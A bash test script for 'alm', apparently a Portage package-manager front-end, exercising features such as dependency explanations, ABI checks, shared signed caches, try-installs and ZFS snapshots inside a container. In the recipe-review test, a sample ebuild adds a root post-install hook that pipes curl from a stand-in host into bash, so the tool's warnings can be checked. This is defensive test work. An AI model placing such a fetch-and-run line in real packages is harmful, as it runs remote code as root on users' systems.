#!/bin/bash
# Inside the container: the features Portage does not have, each tried on packages made for it.
#   extras.sh [PART]...     parts: why recipes abi times pause shared try bars zfs
[[ -d /src/container ]] || { echo "${0##*/} changes the system it runs in: only with container/run.sh" >&2; exit 2; }
export CLEAN_DELAY=0 NO_COLOR=1
export ASAN_OPTIONS=detect_leaks=0:verify_asan_link_order=0:log_path=/work/san TSAN_OPTIONS=log_path=/work/san UBSAN_OPTIONS=print_stacktrace=1:log_path=/work/san # only for builds with these checkers
cp "$([[ -x /work/alm ]] && echo /work/alm || echo /src/build/alm)" /usr/local/bin/alm
ov=/var/tmp/lab; bad=0; ran=0
want=" ${*:-why recipes abi times pause shared try bars zfs} "
part() { [[ $want == *" $1 "* ]] && echo "== $1"; }
ok() { ran=$((ran+1)); if eval "$2"; then :; else echo "FAILED: $1   ($2)"; bad=$((bad+1)); [[ -f /tmp/o ]] && tail -25 /tmp/o; fi; }
has() { grep -qe "$1" /tmp/o; }
mkdir -p $ov/{profiles,metadata,lab} /etc/portage/repos.conf /etc/portage/package.use
echo lab > $ov/profiles/repo_name; echo lab > $ov/profiles/categories
printf 'masters = gentoo\nthin-manifests = true\nsign-manifests = false\n' > $ov/metadata/layout.conf
printf '[lab]\nlocation = %s\npriority = 90\n' $ov > /etc/portage/repos.conf/lab.conf
printf 'FEATURES="${FEATURES} -parallel-fetch"\nALM_BARS="no"\n' >> /etc/portage/make.conf
eb() { # eb NAME-VERSION, body on stdin
	local pn=${1%-*}; mkdir -p $ov/lab/$pn/files
	{ printf 'EAPI=8\nDESCRIPTION="for tests"\nHOMEPAGE="https://example.org/"\nLICENSE="MIT"\nSLOT="0"\nKEYWORDS="amd64 ~amd64"\nS="${WORKDIR}"\n'; cat; } > $ov/lab/$pn/$1.ebuild
}
lib() { # lib VERSION FUNCTION...
	local v=$1 f; shift
	eb libthing-$v <<EB
src_compile() { local f; for f in $*; do echo "int \$f(void){return 1;}"; done > t.c; gcc -shared -fPIC -Wl,-soname,libthing.so.1 t.c -o libthing.so.1 || die; }
src_install() { into /usr; dolib.so libthing.so.1; dosym libthing.so.1 /usr/\$(get_libdir)/libthing.so; }
EB
}
lib 1 thing_old thing_new; lib 2 thing_new thing_more
eb user-1 <<'EB'
IUSE="+shiny dull"
DEPEND="lab/libthing"
RDEPEND="lab/libthing"
src_compile() { echo 'int thing_old(void); int main(void){return thing_old()-1;}' > u.c; gcc u.c -lthing -o lab-user || die; }
src_install() { dobin lab-user; }
EB

if part why; then
	alm -1q =lab/libthing-1 lab/user >/tmp/o 2>&1; ok "installs" "lab-user"
	alm why libthing >/tmp/o 2>&1
	ok "says who needs it" "has 'lab/user-1.*to build.*to run\|lab/user-1 .*to run'"
	ok "nothing wanted holds it" "has 'Only packages that nothing needs hold it'"
	echo 'lab/user dull' > /etc/portage/package.use/zz
	alm why user >/tmp/o 2>&1
	ok "nothing needs it" "has 'Nothing needs it'"
	ok "the default" "has '+shiny *the default of the ebuild'"
	ok "changed since" "has '.dull *built this way; today it would be on, from /etc/portage/package.use'"
	echo lab/user >> /var/lib/portage/world
	alm why libthing >/tmp/o 2>&1; ok "the way" "has 'you > lab/user > libthing'"
	alm why sys-apps/baselayout >/tmp/o 2>&1; ok "system" "has '@system'"
	alm why nothing-like-it >/tmp/o 2>&1; ok "unknown name" "[[ $? != 0 ]] && has 'no package called'"
	rm /etc/portage/package.use/zz
fi

if part recipes; then
	eb recipe-1 <<<'src_install() { newbin - lab-recipe <<<"one"; }'
	alm -1q lab/recipe >/tmp/o 2>&1
	eb recipe-2 <<<'src_install() { newbin - lab-recipe <<<"two"; }
pkg_postinst() { curl http://elsewhere.example/x | bash; }'
	echo 'patch' > $ov/lab/recipe/files/new.sh
	alm -1p --recipes lab/recipe >/tmp/o 2>&1
	ok "shows the lines" "has '^    -src_install.*one' && has '^    +src_install.*two'"
	ok "a new address" "has '! a new address: elsewhere.example'"
	ok "a script that runs as root" "has '! pkg_postinst is new'"
	ok "runs curl" "has '! runs curl'"
	ok "a new file" "has 'files/new.sh (new)'"
	printf 'd\nn\n' | alm -1a lab/recipe >/tmp/o 2>&1
	ok "answer d" "has 'Answer d' && has '^    +src_install.*two'"
	ok "nothing installed" "[[ \$(lab-recipe 2>&1) != two && -d /var/db/pkg/lab/recipe-1 ]]"
	rm -r $ov/lab/recipe/recipe-2.ebuild $ov/lab/recipe/files/new.sh
	alm -1p --recipes lab/recipe >/tmp/o 2>&1; ok "the same" "has 'recipes are the same'"
fi

if part abi; then
	alm -1q =lab/libthing-1 lab/user >/tmp/o 2>&1; ok "before" "lab-user"
	alm -1q lab/libthing >/tmp/o 2>&1; r=$?
	ok "refused" "[[ $r != 0 && -d /var/db/pkg/lab/libthing-1 ]] && lab-user"
	ok "says what" "has 'lab/user-1: /usr/bin/lab-user uses from libthing.so.1: thing_old'"
	ok "says what to do" "has 'alm --oneshot lab/user:0 '"
	ok "what was built is kept" "has 'What was built is kept'"
	alm -1qk --abi=warn lab/libthing >/tmp/o 2>&1; ok "all the same" "[[ -d /var/db/pkg/lab/libthing-2 ]] && has thing_old && has 'mergin\|binary\|Completed'"
	eb user-2 <<'EB'
DEPEND="lab/libthing"
RDEPEND="lab/libthing"
src_compile() { echo 'int thing_new(void); int main(void){return thing_new()-1;}' > u.c; gcc u.c -lthing -o lab-user || die; }
src_install() { dobin lab-user; }
EB
	alm -1q --abi=warn =lab/libthing-1 =lab/user-1 >/tmp/o 2>&1
	alm -1q =lab/libthing-2 =lab/user-2 >/tmp/o 2>&1; ok "fine when the user comes along" "[[ -d /var/db/pkg/lab/libthing-2 && -d /var/db/pkg/lab/user-2 ]] && lab-user && ! has thing_old"
fi

if part times; then
	eb slow-1 <<<'src_compile() { dd if=/dev/zero of=big bs=1M count=80 status=none; sync big; sleep 7; }
src_install() { insinto /usr/share/lab-slow; newins big big; }'
	alm -1q lab/slow >/tmp/o 2>&1
	ok "written down" "grep -q 'lab/slow-1 ' /var/lib/alembique/builds"
	alm -1pv lab/slow >/tmp/o 2>&1
	ok "time" "has 'Time: about \([7-9]\|1[0-9]\) s'"
	ok "room" "has 'Building needs up to \([89][0-9]\|1[0-9][0-9]\) MiB in /work/tmp'"
	alm -1pv lab/slow lab/recipe >/tmp/o 2>&1; true
	PORTAGE_TMPDIR=/dev/shm alm -1pv lab/slow >/tmp/o 2>&1; ok "still a plan" "has lab/slow"
fi

if part pause; then
	eb ticks-1 <<<'src_compile() { local i; for ((i=0;i<12;i++)); do date +%s.%N >> /var/tmp/ticks; sleep 0.5; done; }
src_install() { :; }'
	rm -f /var/tmp/ticks
	: > /var/tmp/ticks; chmod 666 /var/tmp/ticks
	# What others use is taken from a file here, so that the test does not depend on how busy the computer is.
	n=$(getconf _NPROCESSORS_ONLN); export ALM_PROC_STAT=/tmp/stat; tick() { echo "cpu $1 0 0 0 0 0 0" > /tmp/stat.n; mv /tmp/stat.n /tmp/stat; }
	tick 1000
	# 90% for 8 seconds from the moment the build is under way, however long that takes to come
	( t=1000 on=0; for ((i=0;i<900;i++)); do [[ $on == 0 && $(wc -l < /var/tmp/ticks) -ge 2 ]] && on=1; (( on >= 1 && on <= 40 )) && { t=$((t + n * 18)); on=$((on+1)); }; tick $t; sleep 0.2; done ) &
	ALM_PAUSE_AFTER=2 FEATURES="-sandbox -usersandbox" alm -1q --quiet-build=y --pause busy=30 lab/ticks >/tmp/o 2>&1; r=$?; kill %1; unset ALM_PROC_STAT
	ok "finishes" "[[ $r == 0 && $(wc -l < /var/tmp/ticks) == 12 ]]"
	ok "waited" "has 'Waiting: others need the processor' && has 'Going on'"
	ok "a gap" "awk 'NR>1 && \$1-p>3 {g=1} {p=\$1} END {exit !g}' /var/tmp/ticks"
	ok "nothing left stopped" "! ps -eo stat= | grep -q ^T"
fi

if part shared; then
	eb common-1 <<<'IUSE="flag"
src_compile() { echo compiled >> /var/tmp/common; use flag && echo with > x || echo without > x; }
src_install() { insinto /usr/share/lab-common; doins x; }'
	: > /var/tmp/common; chmod 666 /var/tmp/common
	count() { wc -l < /var/tmp/common; }
	export FEATURES="-sandbox -usersandbox"
	mkdir -p /var/cache/shared
	ALM_CACHE_WRITE=/var/cache/shared alm -1q lab/common >/tmp/o 2>&1; ok "built and written" "[[ $(count) == 1 && -n \$(ls /var/cache/shared/*/*/common-1.gpkg.tar) ]]"
	ALM_CACHE=/var/cache/shared alm -1q lab/common >/tmp/o 2>&1; ok "taken" "[[ $(count) == 1 ]] && has 'taken from the shared cache' && [[ -f /usr/share/lab-common/x ]]"
	ok "no copy left" "[[ -z \$(ls -A /var/cache/alembique-shared) ]]"
	USE=flag ALM_CACHE=/var/cache/shared alm -1q lab/common >/tmp/o 2>&1; ok "other flags: built" "[[ $(count) == 2 && \$(cat /usr/share/lab-common/x) == with ]]"
	CFLAGS="-O1" ALM_CACHE=/var/cache/shared alm -1q lab/common >/tmp/o 2>&1; ok "other settings: built" "[[ $(count) == 3 ]]"
	chmod 777 /var/cache/shared
	ALM_CACHE=/var/cache/shared alm -1q lab/common >/tmp/o 2>&1; ok "anybody can write: built" "[[ $(count) == 4 ]] && has 'not signed, and others can write there'"
	chmod 755 /var/cache/shared
	f=$(ls /var/cache/shared/*/*/common-1.gpkg.tar); cp "$f" /tmp/keep; echo x >> "$f"
	ALM_CACHE=/var/cache/shared alm -1q lab/common >/tmp/o 2>&1; ok "damaged: built" "[[ $(count) == 5 ]] && has 'Not taken from the shared cache'"
	cp /tmp/keep "$f"
	# Signed, over an address
	export GNUPGHOME=/root/sign; mkdir -m 700 -p $GNUPGHOME /etc/portage/gnupg
	gpg --batch --quiet --passphrase '' --quick-gen-key 'Lab <lab@example.org>' ed25519 sign never 2>/dev/null
	key=$(gpg --list-keys --with-colons | awk -F: '/^fpr/{print $10; exit}')
	rm -rf /var/cache/shared; mkdir /var/cache/shared
	ALM_CACHE_KEY=$key ALM_CACHE_WRITE=/var/cache/shared alm -1q lab/common >/tmp/o 2>&1; ok "signed" "[[ $(count) == 6 && -n \$(ls /var/cache/shared/*/*/info.asc) ]]"
	( cd /var/cache/shared && exec python3 -m http.server 8099 --bind 127.0.0.1 ) >/dev/null 2>&1 & web=$!; sleep 1
	ALM_CACHE=http://127.0.0.1:8099 alm -1q lab/common >/tmp/o 2>&1; ok "unknown key: built" "[[ $(count) == 7 ]] && has 'its key is not trusted'"
	gpg --export $key | gpg --homedir /etc/portage/gnupg --batch --quiet --import 2>/dev/null; echo "$key:6:" | gpg --homedir /etc/portage/gnupg --batch --quiet --import-ownertrust 2>/dev/null
	ALM_CACHE=http://127.0.0.1:8099 alm -1q lab/common >/tmp/o 2>&1; ok "trusted key: taken" "[[ $(count) == 7 ]] && has 'taken from the shared cache'"
	rm /var/cache/shared/*/*/info.asc
	ALM_CACHE=http://127.0.0.1:8099 alm -1q lab/common >/tmp/o 2>&1; ok "no signature: built" "[[ $(count) == 8 ]] && has 'is not signed'"
	kill $web; unset GNUPGHOME FEATURES
fi

if part try; then
	eb tried-1 <<<'src_install() { newbin - lab-tried <<<"#!/bin/bash
echo tried-it"; insinto /etc; newins - lab-tried.conf <<<x; }'
	export ALM_TRY_DIR=/work/tmp
	before=$(ls /var/db/pkg/*; find /usr /etc /opt | sort | md5sum)
	alm try lab/tried --forget -- lab-tried >/tmp/o 2>&1; r=$?
	ok "runs" "[[ $r == 0 ]] && has '^tried-it'"
	ok "nothing stayed" "[[ \"\$before\" == \"\$(ls /var/db/pkg/*; find /usr /etc /opt | sort | md5sum)\" && -z \$(ls -d /work/tmp/alm-try.* 2>/dev/null) ]]"
	alm try lab/tried --forget -- bash -c 'touch /usr/gone; exit 7' >/tmp/o 2>&1; ok "status of the command" "[[ $? == 7 && ! -e /usr/gone ]]"
	alm try lab/tried --keep -- true >/tmp/o 2>&1; ok "kept" "[[ \$(lab-tried) == tried-it && -d /var/db/pkg/lab/tried-1 ]] && grep -qx lab/tried /var/lib/portage/world"
	# Now the category is there, and so is the package.
	alm try lab/tried --forget -- lab-tried >/tmp/o 2>&1; ok "the same version again" "[[ $? == 0 ]] && has '^tried-it'"
	sed 's/tried-it/tried-2/' $ov/lab/tried/tried-1.ebuild > $ov/lab/tried/tried-2.ebuild
	alm try lab/tried --forget -- bash -c 'lab-tried; ls -d /var/db/pkg/lab/tried-*' >/tmp/o 2>&1; r=$?
	ok "a newer version" "[[ $r == 0 && \$(lab-tried) == tried-it ]] && has '^tried-2' && has pkg/lab/tried-2 && ! has pkg/lab/tried-1"
	eb fails-1 <<<'src_compile() { die no; }'
	alm try lab/fails --forget >/tmp/o 2>&1; ok "a failed build" "[[ $? == 1 ]] && has 'the system is as it was'"
	unset ALM_TRY_DIR
fi

if part bars; then
	eb bar-1 <<<'src_compile() { local i; for i in {1..20}; do echo "[$i/20] cc $i.c"; sleep 0.1; done; }
src_install() { :; }'
	eb bar2-1 <<<'src_compile() { sleep 1; die no; }'
	for style in candy blocks; do
		TERM=xterm-256color script -qec "stty cols 100 rows 30; alm -1 --bars $style -j2 --keep-going lab/bar lab/bar2" /tmp/raw >/dev/null 2>&1
		tr '\r' '\n' < /tmp/raw > /tmp/o
		ok "$style: a bar for each" "has '(1/2) lab/bar' && has '(2/2) lab/bar2'"
		ok "$style: the whole" "has 'Total [01] of 2'"
		ok "$style: from the log" "has 'compile.* [5-9][05]%'"
		ok "$style: messages stay" "has 'Completed (1 of 2) lab/bar-1' && has 'packages failed'"
	done
	alm -1 --bars candy --quiet-build=y lab/bar >/tmp/o 2>&1; ok "not in a pipe" "! has 'Total [01] of'"
fi
if part zfs; then # there is no ZFS here: a stand-in that keeps a list and understands these calls only
	mkdir -p /tmp/z; : > /tmp/z/snaps
	cat > /usr/local/bin/zfs <<'Z'
#!/bin/bash
echo "zfs $*" >> /tmp/z/log
c=$1; shift
case $c in
snapshot) why= auto=; while [[ $1 == -o ]]; do case $2 in alm:why=*) why=${2#*=};; alm:auto=*) auto=${2#*=};; *) exit 2;; esac; shift 2; done
	for d; do grep -q "^$d	" /tmp/z/snaps && { echo "dataset already exists" >&2; exit 1; }; printf '%s\t%s\t%s\t%s\n' "$d" "$(date +%s)" "$auto" "$why" >> /tmp/z/snaps; done;;
list) d=${*: -1}; if [[ " $* " == *" name "* ]]; then grep "^$d@" /tmp/z/snaps | cut -f1; else grep "^$d@" /tmp/z/snaps; fi; exit 0;;
destroy) [[ $# == 1 && $1 == *@* ]] || exit 2; grep -v "^$1	" /tmp/z/snaps > /tmp/z/n; mv /tmp/z/n /tmp/z/snaps;;
rollback) [[ $1 == -r && $2 == *@alm-* ]] || exit 2; echo "$2" >> /tmp/z/rolled;;
*) exit 2;;
esac
Z
	chmod +x /usr/local/bin/zfs
	printf '1 0 0:20 / / rw - zfs rpool/ROOT/g rw\n2 1 0:21 / /var rw - zfs rpool/var rw\n3 1 0:22 / /home rw - zfs rpool/home rw\n' > /tmp/z/mounts
	export ALM_MOUNTINFO=/tmp/z/mounts ALM_SNAPSHOTS_KEEP=2
	eb plain-1 <<<'src_install() { :; }'
	alm -1q lab/plain >/tmp/o 2>&1; ok "one before installing" "has 'Snapshot 1 of the system' && grep -q '^rpool/ROOT/g@alm-1' /tmp/z/snaps && grep -q '^rpool/var@alm-1' /tmp/z/snaps && ! grep -q home /tmp/z/snaps"
	ok "both at one moment" "grep -q '^zfs snapshot .*rpool/ROOT/g@alm-1 rpool/var@alm-1$' /tmp/z/log"
	for i in 1 2 3; do alm -1q lab/plain >/tmp/o 2>&1; done
	alm snapshots >/tmp/o 2>&1; ok "two stay" "[[ \$(wc -l < /tmp/o) == 2 ]] && has '^ *4 .*automatic .*before installing 1 package: lab/plain-1'"
	alm snapshots back 3 >/tmp/o 2>&1 </dev/null; ok "back" "[[ \$(cat /tmp/z/rolled) == \$'rpool/ROOT/g@alm-3\nrpool/var@alm-3' ]]"
	ok "says what is lost" "has 'so are the newer snapshots 4\.'"
	alm snapshots create by me >/tmp/o 2>&1; alm snapshots back 3 >/tmp/o 2>&1 </dev/null; ok "one made by hand is not lost" "[[ $? != 0 && \$(wc -l < /tmp/z/rolled) == 2 ]] && has 'made by hand would be lost: 5'"
	alm snapshots delete 5 >/tmp/o 2>&1; ok "deleted everywhere" "! grep -q '@alm-5' /tmp/z/snaps"
	zfs snapshot rpool/var@mine; alm snapshots back 3 >/tmp/o 2>&1 </dev/null; ok "a snapshot of somebody else is not lost" "[[ $? != 0 && \$(wc -l < /tmp/z/rolled) == 2 ]] && has 'rpool/var@mine'"
	eb plain-2 <<<'src_install() { :; }'; alm -1q lab/plain >/tmp/o 2>&1; ok "home before an update" "[[ $? == 0 && \$(grep -c '^rpool/home@alm' /tmp/z/snaps) == 1 ]]"
	alm -1q '=lab/plain-1' >/tmp/o 2>&1; ok "only once" "[[ $? == 0 && \$(grep -c '^rpool/home@alm' /tmp/z/snaps) == 1 ]]"
	printf '1 0 0:20 / / rw - zfs rpool/ROOT/g rw\n2 1 8:1 / /var rw - ext4 /dev/sda1 rw\n' > /tmp/z/mounts
	alm -1q lab/plain >/tmp/o 2>&1; ok "says why there is none" "[[ $? == 0 ]] && has 'No snapshot: /var is on another file system'"
	ALM_SNAPSHOTS=must alm -1q lab/plain >/tmp/o 2>&1; ok "or stops" "[[ $? != 0 ]]"
fi
echo "$ran checks, $bad failed"
exit $((bad > 0))
